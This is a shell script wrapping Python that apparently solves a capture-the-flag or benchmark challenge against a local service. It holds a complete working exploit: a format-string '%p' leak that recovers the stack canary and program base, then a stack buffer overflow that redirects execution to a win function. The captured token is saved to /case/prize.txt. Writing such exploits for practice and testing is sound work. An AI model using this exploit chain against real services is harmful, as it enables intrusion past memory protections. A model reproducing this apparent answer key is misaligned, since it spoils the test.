#!/bin/bash
python3 -ISB - <<'PY'
import json
import socket
import struct
from pathlib import Path

HOST, PORT = "127.0.0.1", 23611
BANNER = b"hello "


def recv_until(sock, marker):
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            raise SystemExit("connection closed early")
        data += chunk
    return data


def parse_longs(body):
    bounds = []
    pos = 0
    while pos < len(body):
        if body[pos:pos + 5] == b"(nil)":
            bounds.append((pos, 0))
            pos += 5
        elif body[pos:pos + 2] == b"0x":
            bounds.append((pos, 1))
            pos += 2
        else:
            pos += 1
    values = []
    for index, (start, hexed) in enumerate(bounds):
        end = bounds[index + 1][0] if index + 1 < len(bounds) else len(body)
        values.append(0 if hexed == 0 else int(body[start + 2:end], 16))
    return values


with socket.create_connection((HOST, PORT), timeout=3) as sock:
    sock.settimeout(3)
    recv_until(sock, b"tag> ")
    sock.sendall(b"%p" * 30 + b"\n")
    data = recv_until(sock, b"\nnote> ")
    line = data.split(b"\n", 1)[0]
    if not line.startswith(BANNER):
        raise SystemExit("unexpected banner")
    values = parse_longs(line[len(BANNER):])
    if len(values) != 30:
        raise SystemExit("unexpected leak size")
    canary = values[20]
    base = values[26] - 0x1423
    if base & 0xFFF or canary & 0xFF or canary == 0:
        raise SystemExit("unexpected leak layout")
    payload = (b"A" * 120 + struct.pack("<Q", canary) + b"B" * 40
               + struct.pack("<Q", base + 0x1680))
    if len(payload) != 176:
        raise SystemExit("bad payload length")
    sock.sendall(payload)
    sock.shutdown(socket.SHUT_WR)
    out = b""
    while True:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        out += chunk
winner = [row for row in out.splitlines() if row.startswith(b"WIN ")]
if len(winner) != 1 or not winner[0][4:].strip():
    raise SystemExit("no token returned")
Path("/case/prize.txt").write_bytes(winner[0][4:].strip() + b"\n")
print(json.dumps({"schema_version": 1, "answer": "ready"}))
PY
